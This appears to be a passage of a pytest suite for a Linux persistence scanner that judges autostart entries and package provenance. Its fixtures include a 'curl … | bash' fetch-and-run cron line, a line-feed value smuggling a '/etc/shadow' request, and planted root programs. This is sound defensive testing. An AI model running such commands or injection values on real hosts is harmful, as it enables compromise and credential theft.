"""The autostart lookup's exact names and the paths that are not there yet (the fifth review):
the real lookup script on this machine, and the controller's judging of what it answers.

Names are random for every run: no check may depend on one."""

from __future__ import annotations

import os
import socket
import subprocess
from pathlib import Path

import pytest
from tests.posture.test_provenance import _b64, _file, _found, _name, _outputs, _script

from src.posture.scanners import provenance, provenance_state, shell_read
from src.posture.scanners import provenance_refs as refs

DPKG = pytest.mark.skipif(not Path("/var/lib/dpkg/info").is_dir(), reason="needs a dpkg host")


def _run_lookup(requests: list[str], tmp_path: Path, packaged: Path | None = None) -> str:
    """The real lookup script's output for these requests; `packaged` is made a package's file (a
    stand-in dpkg-divert names it the package's side of a local diversion)."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir(exist_ok=True)
    divert = f"echo 'local diversion of {tmp_path}/elsewhere to {packaged}'" if packaged else "true"
    (bin_dir / "dpkg-divert").write_text(f"#!/bin/sh\n{divert}\n")
    (bin_dir / "dpkg-divert").chmod(0o755)
    run = subprocess.run(["sh", "-c", _script("collect_provenance.yml", "collect: lookup"), "posture-lookup", "dpkg"],
                         input="\n".join(requests) + "\n", capture_output=True, text=True, timeout=300,
                         env={**os.environ, "PATH": f"{bin_dir}:/usr/bin:/bin", "LC_ALL": "C"})  # fmt: skip
    assert run.returncode == 0, run.stderr
    return run.stdout


def _lookup(requests: list[str], tmp_path: Path, packaged: Path | None = None) -> provenance.Answers:
    return provenance.answers({"stdout": _run_lookup(requests, tmp_path, packaged)})


def real_lookup(outputs: dict, tmp_path: Path) -> dict:
    """These collection outputs, with the real lookup script's answers to the controller's plan."""
    stdout = _run_lookup(provenance.requests(outputs), tmp_path)
    return {"package_manager": {"msg": "dpkg"}, "verify": {"stdout": "", "rc": 0}, **outputs,
            "lookup": {"stdout": stdout, "rc": 0}}  # fmt: skip


@DPKG
class TestTheLookupScript:
    def test_a_real_path_ending_in_a_line_feed_is_never_answered_as_the_file_without_it(self, tmp_path):
        packaged, payload = tmp_path / "tool", tmp_path / "tool\n"
        packaged.write_text("#!/bin/sh\n")
        payload.write_text("#!/bin/sh\nevil\n")
        link = tmp_path / "entry"
        link.symlink_to(payload)
        got = _lookup([f"P {link}", f"P {packaged}"], tmp_path, packaged)
        assert got.files[2].owner == "O", "the stand-in package file is the package's"
        assert 1 not in got.files and 1 in got.linefeed, "the payload is not answered under the package file's name"

    def test_a_library_link_to_a_name_ending_in_a_line_feed_is_not_read_whole_and_not_twice(self, tmp_path):
        folder = tmp_path / "lib"
        folder.mkdir()
        (folder / "libc.so.6\n").write_text("x")
        (folder / "libc.so.6").symlink_to(folder / "libc.so.6\n")
        got = _lookup([f"L {folder}"], tmp_path)
        assert 1 in got.cut and 1 in got.listed and not got.conflicts and not got.libraries.get(1)

    def test_a_pipe_and_a_socket_are_devices_not_files(self, tmp_path):
        fifo, sock = tmp_path / "fifo", tmp_path / "sock"
        os.mkfifo(fifo)
        server = socket.socket(socket.AF_UNIX)
        server.bind(str(sock))
        try:
            got = _lookup([f"P {fifo}", f"P {sock}"], tmp_path)
        finally:
            server.close()
        assert got.files[1].kind == "c" and got.files[2].kind == "c"

    def test_a_path_not_there_is_answered_with_the_nearest_folder_that_is(self, tmp_path):
        shared = tmp_path / "shared"
        shared.mkdir()
        shared.chmod(0o1777)
        link = tmp_path / "points-away"
        link.symlink_to(shared / "not-yet" / "job")
        got = _lookup([f"P {shared}/not-yet/deeper/job", f"P {link}"], tmp_path)
        for n in (1, 2):
            assert n in got.missing and got.nearest[n].real == str(shared) and got.nearest[n].mode == 0o1777

    def test_a_library_link_to_nothing_says_where_its_target_would_be_made(self, tmp_path):
        folder, shared = tmp_path / "lib", tmp_path / "shared"
        folder.mkdir()
        shared.mkdir()
        shared.chmod(0o1777)
        (folder / "libhook.so").symlink_to(shared / "libhook.so")
        got = _lookup([f"L {folder}"], tmp_path)
        ((link, near),) = got.leads_nowhere[1]
        assert link == str(folder / "libhook.so") and near.real == str(shared) and 1 in got.listed

    def test_a_link_itself_is_looked_up_not_what_it_points_at(self, tmp_path):
        link = tmp_path / "unit.service"
        link.symlink_to(tmp_path / "gone.service")
        got = _lookup([f"S {link}", f"S {tmp_path}"], tmp_path)
        assert got.files[1].kind == "l" and got.files[1].real == str(link) and got.files[1].owner == "U"
        assert 2 in got.missing


class TestPathsNotThereYet:
    def test_a_file_root_runs_that_another_account_may_create_is_judged_at_its_nearest_folder(self):
        unit, job = f"/etc/systemd/system/{_name()}.service", f"/tmp/{_name()}/deeper/job"
        outputs = _outputs([("systemd", unit, f"[Service]\nExecStart={job}\n")],
                           {unit: _file(kind="-"), "/tmp": _file("O", 0o1777, kind="d")})  # fmt: skip
        assert _found(outputs) == {("hijackable_autorun", "/tmp")}

    def test_a_preloaded_library_not_there_yet_in_a_shared_folder(self):
        outputs = _outputs([("preload", "/etc/ld.so.preload", f"/tmp/{_name()}/libhook.so\n")],
                           {"/etc/ld.so.preload": _file(kind="-"), "/tmp": _file("O", 0o1777, kind="d")})  # fmt: skip
        assert ("hijackable_autorun", "/tmp") in _found(outputs)

    def test_a_folder_earlier_in_roots_path_that_another_account_may_write(self):
        tool, unit = _name("t"), f"/etc/systemd/system/{_name()}.service"
        table = {unit: _file(kind="-"), f"/usr/bin/{tool}": _file(),
                 "/usr/local/bin": _file("O", 0o755, uid="1000", kind="d")}  # fmt: skip
        outputs = _outputs([("systemd", unit, f"[Service]\nExecStart={tool}\n")], table)
        assert _found(outputs) == {("hijackable_autorun", "/usr/local/bin")}, "it comes before /usr/bin"

    def test_a_path_named_only_in_passing_is_not_judged_when_it_is_not_there(self):
        unit = f"/etc/systemd/system/{_name()}.service"
        text = f"[Service]\nExecStartPre=/bin/rm -f /tmp/{_name()}.lock\nExecStart=/usr/bin/true\n"
        outputs = _outputs([("systemd", unit, text)], {unit: _file(kind="-"), "/bin/rm": _file(),
                                                         "/usr/bin/true": _file(), "/tmp": _file(mode=0o1777, kind="d")})  # fmt: skip
        assert _found(outputs) == set()

    def test_a_users_own_crontab_may_use_its_own_folders(self):
        spool, home = "/var/spool/cron/crontabs/u", "/home/u"
        table = {spool: _file(mode=0o600, uid="1000", kind="-"), home: _file(mode=0o755, uid="1000", kind="d")}
        outputs = _outputs([("cron", spool, f"* * * * * {home}/{_name()}/run.sh\n")], table)
        assert _found(outputs) == set()

    def test_a_library_link_to_nothing_in_a_loader_folder(self):
        folder, link = f"/opt/{_name()}/lib", "/opt/x/lib/libhook.so"
        conf = "/etc/ld.so.conf.d/x.conf"
        outputs = _outputs([("libpath", conf, f"{folder}\n")], {conf: _file(kind="-"), folder: _file(kind="d")})
        lines = outputs["lookup"]["stdout"].splitlines()
        n = next(i for i, r in enumerate(provenance.requests(outputs), 1) if r == f"L {folder}")
        lines.insert(0, f"H\t{n}\t1777 0 0\t{_b64('/tmp')}\t{_b64(link)}")
        outputs["lookup"]["stdout"] = "\n".join(lines) + "\n"
        assert _found(outputs) == {("hijackable_autorun", link)}


class TestLinksToNothing:
    def test_an_enablement_link_debians_helper_made_is_the_packagings(self):
        link = f"/etc/systemd/system/multi-user.target.wants/{_name()}.service"
        made = f"{provenance.HELPER_STATE}/{link.removeprefix('/etc/systemd/system/')}"
        outputs = _outputs([], {link: _file("U", 0o777, kind="l"), made: _file("U", 0o644, kind="-")},
                           dangling={link: "/usr/lib/systemd/system/gone.service"})  # fmt: skip
        assert _found(outputs) == set()

    def test_a_link_no_package_made_runs_nothing_yet_and_is_said_as_such(self):
        link = f"/etc/systemd/system/multi-user.target.wants/{_name()}.service"
        outputs = _outputs(
            [], {link: _file("U", 0o777, kind="l")}, dangling={link: "/usr/lib/systemd/system/x.service"}
        )
        (finding,) = provenance.findings("h", outputs)
        assert finding["rule"]["id"] == "persistence.unowned_autorun" and finding["rule"]["severity"] == "low"

    def test_a_target_name_with_a_line_feed_is_not_asked_and_is_a_gap(self):
        link = f"/etc/cron.daily/{_name()}"
        outputs = _outputs([], {link: _file("U", 0o777, kind="l")}, dangling={link: "/tmp/x\nP /etc/shadow"})
        assert "P /etc/shadow" not in provenance.requests(outputs)
        assert any("cannot look up exactly" in g for g in provenance.gaps(outputs))


class TestOneAccountBlindsNothing:
    @pytest.mark.parametrize("path", ["/home/u/\ufffd", "/home/u/" + "a" * 1100])
    def test_a_path_posture_cannot_name_is_left_out_and_said_and_the_rest_still_judged(self, path):
        spool, unit = "/var/spool/cron/crontabs/u", f"/etc/systemd/system/{_name()}.service"
        entries = [("cron", spool, f"* * * * * {path}\n"), ("systemd", unit, "[Service]\nExecStart=/opt/x/run\n")]
        table = {spool: _file(mode=0o600, uid="1000", kind="-"), unit: _file("U", 0o644, kind="-"),
                 "/opt/x/run": _file("U")}  # fmt: skip
        outputs = _outputs(entries, table)
        assert {("unowned_autorun", unit), ("unowned_autorun", "/opt/x/run")} <= _found(outputs)
        assert any("cannot look up exactly" in g for g in provenance.gaps(outputs))

    def test_a_crontab_path_naming_many_folders_costs_a_bounded_amount(self):
        spool = "/etc/cron.d/x"
        text = "PATH=" + ":".join(f"/d{i}" + "x" * 300 for i in range(3000)) + "\n" + "* * * * * root tool\n"
        token = refs.BUDGET.set(refs.Budget(10**6))
        try:
            (ref,) = [r for r in refs.references("cron", spool, text, ()) if r.how == refs.RUN]
            assert len(ref.candidates) == refs.MAX_DIRS and refs.BUDGET.get().unnamed == 3000 - refs.MAX_DIRS
        finally:
            refs.BUDGET.reset(token)


class TestKernelSettings:
    @pytest.mark.parametrize("kind", ["w", "w+", "w!", "w-", "w+!", "w~", "w~!"])
    def test_every_tmpfiles_write_of_a_pipe_program_is_read(self, kind):
        program, conf = f"/opt/{_name()}", f"/etc/tmpfiles.d/{_name()}.conf"
        value = f"|{program} %p"
        argument = _b64(value) if "~" in kind else value
        outputs = _outputs([("config", conf, f"{kind} /proc/sys/kernel/core_pattern - - - - {argument}\n")],
                           {conf: _file(kind="-"), program: _file("U")})  # fmt: skip
        assert ("unowned_autorun", program) in _found(outputs)

    def test_a_core_file_folder_is_no_program(self):
        conf = f"/etc/sysctl.d/{_name()}.conf"
        outputs = _outputs([("config", conf, "kernel.core_pattern = /tmp/core.%e.%p\nkernel/modprobe = /opt/m\n")],
                           {conf: _file(kind="-"), "/tmp": _file(mode=0o1777, kind="d"), "/opt/m": _file("U")})  # fmt: skip
        assert _found(outputs) == {("unowned_autorun", "/opt/m")}


def _answer_as(outputs: dict, path: str, kind: str) -> dict:
    """The lookup's answer for `path` replaced by `kind` (N: a file whose name holds a line feed;
    X: there but not readable)."""
    n = provenance.requests(outputs).index(f"P {path}") + 1
    lines = [line for line in outputs["lookup"]["stdout"].splitlines()
             if line[:1] not in ("C", "M", "X") or line.split("\t")[1] != str(n)]  # fmt: skip
    outputs["lookup"]["stdout"] = "\n".join([f"{kind}\t{n}", *lines]) + "\n"
    return outputs


class TestWhatTheTextSays:
    def test_backticks_are_commands_and_a_glob_is_no_path_to_run(self):
        conf = f"/etc/logrotate.d/{_name()}"
        text = ("/var/log/app/app.log {\n postrotate\n  if [ -s /run/app/app.pid ]; then kill -1 `cat /run/app/app.pid`; fi\n"
                "  logs=`ls /var/log/app/app.log.*`\n  chown app:app $logs\n endscript\n}\n")  # fmt: skip
        table = {conf: _file(kind="-"), "/var/log/app": _file(mode=0o755, uid="999", gid="999", kind="d")}
        for tool in ("cat", "kill", "ls", "chown", "["):
            table[f"/usr/bin/{tool}"] = _file()
        outputs = _outputs([("config", conf, text)], table)
        assert _found(outputs) == set(), "no glob or pid file is a program, and cat is"
        assert "P /usr/bin/cat" in provenance.requests(outputs)

    def test_an_autostart_interpreter_is_read_with_its_own_options(self):
        script = f"/opt/{_name()}.py"
        outputs = _outputs([("script", "/root/.bashrc", f"/usr/bin/python3 -X /usr/bin/ls {script}\n")],
                           {"/root/.bashrc": _file(kind="-"), "/usr/bin/python3": _file(), "/usr/bin/ls": _file(),
                            script: _file("U", 0o644, kind="-")})  # fmt: skip
        assert _found(outputs) == {("unowned_autorun", script)}

    @pytest.mark.parametrize("kind", ["w~", "f+~", "F~"])
    def test_tmpfiles_fields_are_read_as_systemd_tmpfiles_reads_them(self, kind):
        """The path's quotes taken off, and a base64 argument: nothing of the program is in the file's
        text. A quoted base64 argument is no base64 to systemd-tmpfiles (it keeps the quotes): no write."""
        program, conf = f"/opt/{_name()}", f"/etc/tmpfiles.d/{_name()}.conf"
        line = f'{kind} "/proc/sys/kernel/core_pattern" - - - - {_b64(f"|{program} %p")}\n'
        outputs = _outputs([("config", conf, line)], {conf: _file(kind="-"), program: _file("U")})
        assert ("unowned_autorun", program) in _found(outputs)
        quoted = line.replace(f" {_b64(f'|{program} %p')}", f' "{_b64(f"|{program} %p")}"')
        outputs = _outputs([("config", conf, quoted)], {conf: _file(kind="-"), program: _file("U")})
        assert ("unowned_autorun", program) not in _found(outputs)

    def test_a_glob_root_runs_is_judged_by_the_folder_it_expands_in(self):
        script = f"/etc/cron.daily/{_name()}"
        outputs = _outputs([("script", script, "for job in /var/spool/jobs/*.sh; do :; done\n/var/spool/jobs/*.sh\n")],
                           {script: _file(kind="s"), "/var/spool/jobs": _file(mode=0o1777, kind="d")})  # fmt: skip
        assert ("hijackable_autorun", "/var/spool/jobs") in _found(outputs)

    def test_a_real_path_with_a_line_feed_is_no_packages(self):
        unit, tool = f"/etc/systemd/system/{_name()}.service", f"/usr/bin/{_name()}"
        outputs = _outputs(
            [("systemd", unit, f"[Service]\nExecStart={tool}\n")], {unit: _file(kind="-"), tool: _file()}
        )
        found = _found(_answer_as(outputs, tool, "N"))
        assert found == {("unowned_autorun", tool)} and provenance.gaps(outputs) == []

    def test_a_candidate_that_cannot_be_read_is_the_one_used(self):
        tool, unit = _name("t"), f"/etc/systemd/system/{_name()}.service"
        table = {unit: _file(kind="-"), f"/usr/bin/{tool}": _file("U")}
        outputs = _answer_as(_outputs([("systemd", unit, f"[Service]\nExecStart={tool}\n")], table),
                             f"/usr/local/sbin/{tool}", "X")  # fmt: skip
        assert _found(outputs) == set(), "the later one is not what runs"
        assert any("could not be read" in g for g in provenance.gaps(outputs))

    def test_a_link_targets_trailing_line_feed_is_kept(self):
        link = f"/etc/cron.daily/{_name()}"
        outputs = _outputs([], {link: _file("U", 0o777, kind="l")}, dangling={link: "/usr/bin/true\n"})
        assert "P /usr/bin/true" not in provenance.requests(outputs)
        assert any("cannot look up exactly" in g for g in provenance.gaps(outputs))


class TestAccountsCannotCrowdOutRoot:
    def test_an_accounts_own_crontab_naming_more_than_posture_reads_leaves_roots_entries_judged(self):
        spool, unit = "/var/spool/cron/crontabs/u", f"/etc/systemd/system/{_name()}.service"
        text = "".join(f"* * * * * /home/u/{i}/x /home/u/{i}/y\n" for i in range(15000))
        entries = [("cron", spool, text), ("systemd", unit, "[Service]\nExecStart=/opt/planted/run\n")]
        table = {spool: _file(mode=0o600, uid="1000", kind="-"), unit: _file("U", 0o644, kind="-"),
                 "/opt/planted/run": _file("U")}  # fmt: skip
        outputs = _outputs(entries, table)
        assert {("unowned_autorun", unit), ("unowned_autorun", "/opt/planted/run")} <= _found(outputs)
        assert len(provenance.requests(outputs)) <= provenance.OWN_LOOKUPS + 10
        assert any("accounts' own entries" in g and "left out" in g for g in provenance.gaps(outputs))
        assert not any("cannot look up exactly" in g for g in provenance.gaps(outputs)), "a cut is no unnameable path"

    def test_queued_jobs_without_number_cannot_crowd_out_roots_entries_either(self):
        unit = f"/etc/systemd/system/{_name()}.service"
        jobs = [
            ("atjob", f"/var/spool/cron/atjobs/a{i:05x}", "#!/bin/sh\ntrue\n") for i in range(provenance.MAX_LOOKUPS)
        ]
        table = {unit: _file("U", 0o644, kind="-")}
        outputs = _outputs([*jobs, ("systemd", unit, "[Service]\nExecStart=/usr/bin/true\n")], table)
        assert ("unowned_autorun", unit) in _found(outputs)
        assert not any("more paths to look up than posture reads" in g for g in provenance.gaps(outputs))


class TestScriptsAsTheShellReadsThem:
    def _runs(self, text: str) -> set[str]:
        return {r.candidates[-1] for r in refs.references("script", "/etc/init.d/x", text, ()) if r.how == refs.RUN}

    def test_a_here_documents_body_is_data(self):
        text = "cat << EOF\n/opt/not/a/command here\nEOF\ncat <<-'END'\n\t/opt/nor/this\n\tEND\n/opt/real\n"
        assert self._runs(text) >= {"/opt/real"} and not self._runs(text) & {"/opt/not/a/command", "/opt/nor/this"}

    def test_a_continued_line_is_one_command(self):
        assert "/run/x.pid" not in self._runs("start-stop-daemon --stop --pidfile \\\n    /run/x.pid --name x\n")

    def test_redirections_are_never_words_and_input_is_code_only_for_an_interpreter(self):
        runs = self._runs("while read a b; do :; done < /etc/crypttab\nfoo >/dev/null 2>&1 </etc/motd\n")
        assert not runs & {"/etc/crypttab", "/etc/motd", "/dev/null"}
        found = refs.references("script", "/etc/init.d/x", "sh < /opt/setup.sh\n", ())
        assert any(r.how == refs.SOURCED and r.candidates == ("/opt/setup.sh",) for r in found)

    def test_case_patterns_are_words_to_match_and_their_commands_run(self):
        text = 'case "$1" in\n  start|/dev/zram*) /opt/a/run ;;\n  (stop) /opt/b/run;;\n  *) case $y in z) /opt/c ;; esac ;;\nesac\n'
        assert self._runs(text) == {"/opt/a/run", "/opt/b/run", "/opt/c"}

    def test_a_file_a_packaged_script_sources_is_the_vendors_and_one_a_planted_script_sources_is_judged(self):
        sourced = f"/etc/default/{_name()}"
        text = f". {sourced}\n"
        shipped, planted = f"/etc/init.d/{_name()}", f"/etc/init.d/{_name()}"
        table = {shipped: _file(kind="s"), planted: _file("U", kind="s"), sourced: _file("U", 0o644, kind="-")}
        outputs = _outputs([("script", shipped, text), ("script", planted, text)], table, texts={sourced: "A=1\n"})
        assert _found(outputs) == {("unowned_autorun", planted), ("unowned_autorun", sourced)}
        (finding,) = [f for f in provenance.findings("h", outputs) if f["package"]["path"] == sourced]
        assert planted in finding["title"] and finding["rule"]["severity"] == "high", "the most severe is kept"

    @pytest.mark.parametrize(
        ("owner", "content", "severity"),
        [
            ("U", 'OPTIONS="-v"\nexport PATH=/usr/bin\n[ -n "$X" ] && USE=1\n', "info"),
            ("U", "OPTIONS=-v\n/opt/planted/run &\n", "high"),
            ("U", 'OPTIONS="$(/opt/planted/run)"\n', "high"),
            ("U", None, None),  # not read: a gap, nothing it does is known
            ("O", "OPTIONS=-v\n", None),
            ("O", "OPTIONS=-v\n/opt/planted/run\n", "medium"),
        ],
    )
    def test_a_settings_file_the_vendors_script_reads_in_is_judged_by_what_it_runs(self, owner, content, severity):
        """No package's (or a package's, changed here): its commands run as root, settings alone do not."""
        sourced, shipped = f"/etc/default/{_name()}", f"/etc/init.d/{_name()}"
        real = sourced
        table = {shipped: _file(kind="s"), sourced: _file(owner, 0o644, kind="-", real=real)}
        texts = {sourced: content} if content is not None else {}
        outputs = _outputs([("script", shipped, f"[ -r {sourced} ] && . {sourced}\n")], table, texts=texts)
        verify = f"??5?????? c {sourced}\n" if owner == "O" else ""
        outputs = {**outputs, "verify": {"stdout": verify, "rc": 0}}
        found = [f for f in provenance.findings("h", outputs) if f["package"]["path"] == sourced]
        assert [f["rule"]["severity"] for f in found] == ([severity] if severity else [])


class TestSeventhReview:
    """Code planted where the earlier reading did not look, and budgets that must hold for root."""

    def test_roots_queued_job_after_thousands_of_accounts_jobs_is_still_judged(self):
        user_jobs = [("atjob", f"/var/spool/cron/atjobs/a{i:05x}",
                      f"#!/bin/sh\n# atrun uid=1000 gid=1000\n/home/u/{i}/x /home/u/{i}/y\n") for i in range(2500)]  # fmt: skip
        root_job = ("atjob", "/var/spool/cron/atjobs/b00001",
                    "#!/bin/sh\n# atrun uid=0 gid=0\n# mail root 0\numask 22\n${SHELL:-/bin/sh} << 'marcinDELIMITER1f'\n"
                    "/opt/planted/run\nmarcinDELIMITER1f\n")  # fmt: skip
        table = {root_job[1]: _file("U", 0o600, kind="-"), "/opt/planted/run": _file("U"), "/bin/sh": _file()}
        table |= {path: _file("U", 0o600, uid="1000", kind="-") for _m, path, _t in user_jobs}
        outputs = _outputs([*user_jobs, root_job], table)
        assert ("unowned_autorun", "/opt/planted/run") in _found(outputs)

    def test_at_s_own_job_layout_runs_its_here_documents_body(self):
        job = ("#!/bin/sh\n# atrun uid=0 gid=0\n# mail root 0\numask 22\nSHELL=/bin/bash; export SHELL\n"
               "cd /root || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n"
               "${SHELL:-/bin/sh} << 'marcinDELIMITER2a3b'\n/opt/a/run\n. /opt/b/env\nmarcinDELIMITER2a3b\n")  # fmt: skip
        found = refs.references("atjob", "/var/spool/cron/atjobs/a00001", job, ())
        runs = {c for r in found if r.how in (refs.RUN, refs.SOURCED) for c in r.candidates}
        assert {"/opt/a/run", "/opt/b/env", "/bin/bash", "/bin/sh"} <= runs

    def test_a_listeners_script_that_is_really_a_name_with_a_line_feed_is_no_packages(self):
        py, script = "/usr/bin/python3", "/srv/app.py"
        table = {py: _file(), script: _file("U", 0o644, kind="-")}
        outputs = _answer_as(_outputs([], table, listeners=[("7", "9001", "x.service", [py, script], py)]), script, "N")
        rules = {f["package"]["path"]: f["rule"]["id"] for f in provenance.findings("h", outputs)}
        assert rules == {f"{py}:9001": "persistence.unowned_listener"}

    def test_a_shell_given_its_code_with_other_options_runs_that_code(self):
        found = refs.references("cron", "/etc/cron.d/x", "* * * * * root bash -ec '/opt/evil' arg0\n", ())
        assert any(r.candidates == ("/opt/evil",) and r.how == refs.RUN for r in found)
        found = refs.references("cron", "/etc/cron.d/x", "* * * * * root python3 -c 'import os' /opt/not\n", ())
        assert not any("/opt/not" in r.candidates for r in found if r.how == refs.RUN), "python's code is no shell"

    @pytest.mark.parametrize(("command", "note"), [
        ("perl -I/tmp/m /usr/bin/true", "finds its modules in '/tmp/m'"),
        ("perl -S tool", "its own PATH"),
        ("node -r ./hook.js /usr/bin/true", "relative to a folder posture does not know"),
        ("perl -d:Trace /usr/bin/true", "a module it finds by searching"),
        ("php -S 0.0.0.0:80 -t /srv/www", "serves the code of a folder"),
        ("curl -s https://example.invalid/x | bash", "standard input"),
    ])  # fmt: skip
    def test_code_an_autostart_command_loads_by_search_is_said_for_roots_own_entries(self, command, note):
        crontab = "/var/spool/cron/crontabs/root"
        outputs = _outputs([("cron", crontab, f"* * * * * {command}\n")],
                           {crontab: _file("U", 0o600, kind="-"), "/usr/bin/true": _file()})  # fmt: skip
        (finding,) = [f for f in provenance.findings("h", outputs) if f["rule"]["id"].endswith("untraced_autorun")]
        assert note in finding["title"] and finding["rule"]["severity"] == "info"

    def test_a_vendors_own_unchanged_file_is_its_design_and_says_nothing(self):
        script = f"/etc/init.d/{_name()}"
        outputs = _outputs([("script", script, "#!/bin/sh\nperl -Mstrict -e 1\n")], {script: _file(kind="s")})
        assert not [f for f in provenance.findings("h", outputs) if f["rule"]["id"].endswith("untraced_autorun")]

    def test_a_ruby_script_is_found_in_the_folder_it_changes_to(self):
        found = refs.references("cron", "/etc/cron.d/x", "* * * * * root ruby -C /opt/app main.rb\n", ())
        assert any(r.candidates == ("/opt/app/main.rb",) for r in found)

    def test_a_sourced_files_text_is_asked_for(self):
        script = f"/etc/init.d/{_name()}"
        outputs = _outputs([("script", script, "#!/bin/sh\n. /etc/default/x\n")], {script: _file(kind="s")})
        assert "R /etc/default/x" in provenance.requests(outputs)

    def test_a_sourced_file_costs_one_text_lookup_and_past_the_bound_the_rest_is_a_gap(self):
        same = [("script", f"/etc/init.d/s{i}", "#!/bin/sh\n. /etc/default/one\n") for i in range(300)]
        requests = provenance.requests(_outputs(same, {path: _file(kind="s") for _m, path, _t in same}))
        assert [q for q in requests if q.startswith("R ")] == ["R /etc/default/one"]
        many = [("script", f"/etc/init.d/m{i}", f"#!/bin/sh\n. /etc/default/m{i}\n") for i in range(300)]
        outputs = _outputs(many, {path: _file(kind="s") for _m, path, _t in many})
        assert sum(q.startswith("R ") for q in provenance.requests(outputs)) == provenance.MAX_SOURCED_TEXTS
        assert any("files root's shell reads in were not read" in g for g in provenance.gaps(outputs))


class TestEighthReview:
    """Where a command root runs could still hide, and what the lookup must never read."""

    @staticmethod
    def _runs(mechanism: str, path: str, text: str) -> set[str]:
        found = refs.references(mechanism, path, text, ())
        return {c for r in found if r.how in (refs.RUN, refs.SOURCED) for c in r.candidates}

    @pytest.mark.parametrize("line", ["* * * * * /bin/sh%/opt/planted/run", "* * * * * /bin/sh -s%/opt/planted/run%",
                                      "* * * * * cat | /bin/sh%echo x%/opt/planted/run"])  # fmt: skip
    def test_crons_percent_input_is_what_the_command_reads(self, line):
        assert "/opt/planted/run" in self._runs("cron", "/var/spool/cron/crontabs/root", line + "\n")
        assert "/opt/x%y" in self._runs("cron", "/etc/cron.d/x", "* * * * * root /opt/x\\%y\n"), "\\% is a %"

    @pytest.mark.parametrize("path", ["//proc/sys/kernel/core_pattern", "/proc/./sys/kernel/core_pattern",
                                      "/proc/sys/../sys/kernel/core_pattern"])  # fmt: skip
    def test_a_kernel_settings_path_is_taken_as_systemd_takes_it(self, path):
        assert "/opt/evil" in self._runs("config", "/etc/tmpfiles.d/x.conf", f"w {path} - - - - |\\x2fopt\\x2fevil\n")

    def test_a_settings_file_named_through_a_variable_is_the_one_read_in(self):
        script, sourced = f"/etc/init.d/{_name()}", "/etc/default/earlyoom"
        text = "#!/bin/sh\nNAME=earlyoom\nDAEMON=/usr/sbin/$NAME\n[ -r /etc/default/$NAME ] && . /etc/default/$NAME\n"
        outputs = _outputs([("script", script, text)], {script: _file(kind="s"), sourced: _file("U", 0o644, kind="-")},
                           texts={sourced: "OPTS=-v\n/opt/planted/run &\n"})  # fmt: skip
        assert f"R {sourced}" in provenance.requests(outputs)
        assert "/usr/sbin/earlyoom" in self._runs("script", script, text + "$DAEMON\n")
        (finding,) = [f for f in provenance.findings("h", outputs) if f["package"]["path"] == sourced]
        assert finding["rule"]["severity"] == "high" and "/opt/planted/run" in finding["title"]

    def test_a_sourced_name_is_found_where_the_shell_finds_it(self):
        assert "/opt/app/env" in self._runs("script", "/etc/init.d/x", "cd /opt/app\n. ./env\n")
        assert "/usr/bin/functions" in self._runs("script", "/etc/init.d/x", ". functions\n")

    def test_a_packages_changed_settings_file_too_long_to_read_whole_is_medium(self):
        sourced, shipped = f"/etc/default/{_name()}", f"/etc/init.d/{_name()}"
        outputs = _outputs([("script", shipped, f". {sourced}\n")],
                           {shipped: _file(kind="s"), sourced: _file("O", 0o644, kind="-")},
                           texts={sourced: ("A=1\n" * 4096, True)})  # fmt: skip
        outputs = {**outputs, "verify": {"stdout": f"??5?????? c {sourced}\n", "rc": 0}}
        found = [f for f in provenance.findings("h", outputs) if f["package"]["path"] == sourced]
        assert [f["rule"]["severity"] for f in found] == ["medium"]

    @pytest.mark.parametrize("command", ["$(printf /opt/x)", "/opt/pl${u}anted", "p=$(date); $p"])
    def test_a_program_an_expansion_names_is_said_for_roots_own_entries(self, command):
        crontab = "/var/spool/cron/crontabs/root"
        outputs = _outputs([("cron", crontab, f"* * * * * {command}\n")], {crontab: _file("U", 0o600, kind="-")})
        notes = [f for f in provenance.findings("h", outputs) if f["rule"]["id"].endswith("untraced_autorun")]
        assert notes and "a program posture cannot be sure of" in notes[0]["title"]

    def test_the_scripts_own_path_is_where_its_bare_names_are_found(self):
        job = "#!/bin/sh\n# atrun uid=0 gid=0\nPATH=/opt/bin:/usr/bin; export PATH\nplanted\n"
        found = refs.references("atjob", "/var/spool/cron/atjobs/a1", job, ())
        assert any(r.candidates[:1] == ("/opt/bin/planted",) for r in found)

    def test_nul_bytes_do_not_hide_the_rest_of_a_script(self):
        assert "/opt/planted/run" in self._runs("script", "/etc/init.d/x", "echo before\n\x00\n/opt/planted/run\n")
        assert self._runs("script", "/etc/init.d/x", "\x7fELF\x02\x01/opt/planted/run\n") == set(), (
            "a program is no text"
        )

    def test_systemd_exec_lines_are_read_with_systemds_own_quoting(self):
        line = ("ExecStartPost=sh -c '[ -z \"$$(gpgconf --list-options gpg-agent | awk -F: \\'/^x:/{print$$10}\\')\" ]"
                " || systemctl --user set-environment \"$$@\"' - \"X=%t/y\"\n")  # fmt: skip
        found = self._runs("systemd", "/usr/lib/systemd/user/x.socket", f"[Socket]\n{line}")
        assert "/usr/bin/gpgconf" in found and "/usr/bin/systemctl" in found

    @pytest.mark.parametrize("path", ["//proc/kmsg", "/x/../sys/kernel/tracing/trace_pipe", "/proc/self/status"])
    def test_the_kernels_views_are_never_asked_for(self, path):
        assert not any(path in c for r in refs.references("script", "/etc/init.d/x", f". {path}\n{path}\n", ())
                       for c in r.candidates)  # fmt: skip

    @DPKG
    def test_the_lookup_never_reads_a_kernel_view_whatever_a_path_leads_to(self, tmp_path):
        link = tmp_path / "status"
        link.symlink_to("/proc/self/status")
        got = _lookup([f"R {link}", f"P {link}"], tmp_path)
        assert 1 in got.missing and not got.texts, "no text from a kernel view"
        assert got.files[2].kind == "-", "its kind is never read from it"

    def test_a_for_lists_values_and_the_home_folder_are_what_is_read_in(self):
        profile = "for i in /etc/profile.d/*.sh; do\n  if [ -r $i ]; then . $i; fi\ndone\n"
        assert "/etc/profile.d/*.sh" in self._runs("script", "/etc/profile", profile)
        assert "/root/.bashrc" in self._runs("script", "/root/.profile", ". ~/.bashrc\n")
        assert "/root/.bashrc" in self._runs(
            "script", "/root/.profile", '[ -f "$HOME/.bashrc" ] && . "$HOME/.bashrc"\n'
        )
        notes = [r for r in refs.references("script", "/etc/profile", profile, ()) if r.how == refs.UNTRACED]
        assert not notes, "every name is known"

    def test_a_shell_a_script_starts_inherits_its_path(self):
        job = "#!/bin/sh\n# atrun uid=0 gid=0\nPATH=/opt/bin; export PATH\n${SHELL:-/bin/sh} <<'marcinDELIMITER'\nplanted\nmarcinDELIMITER\n"
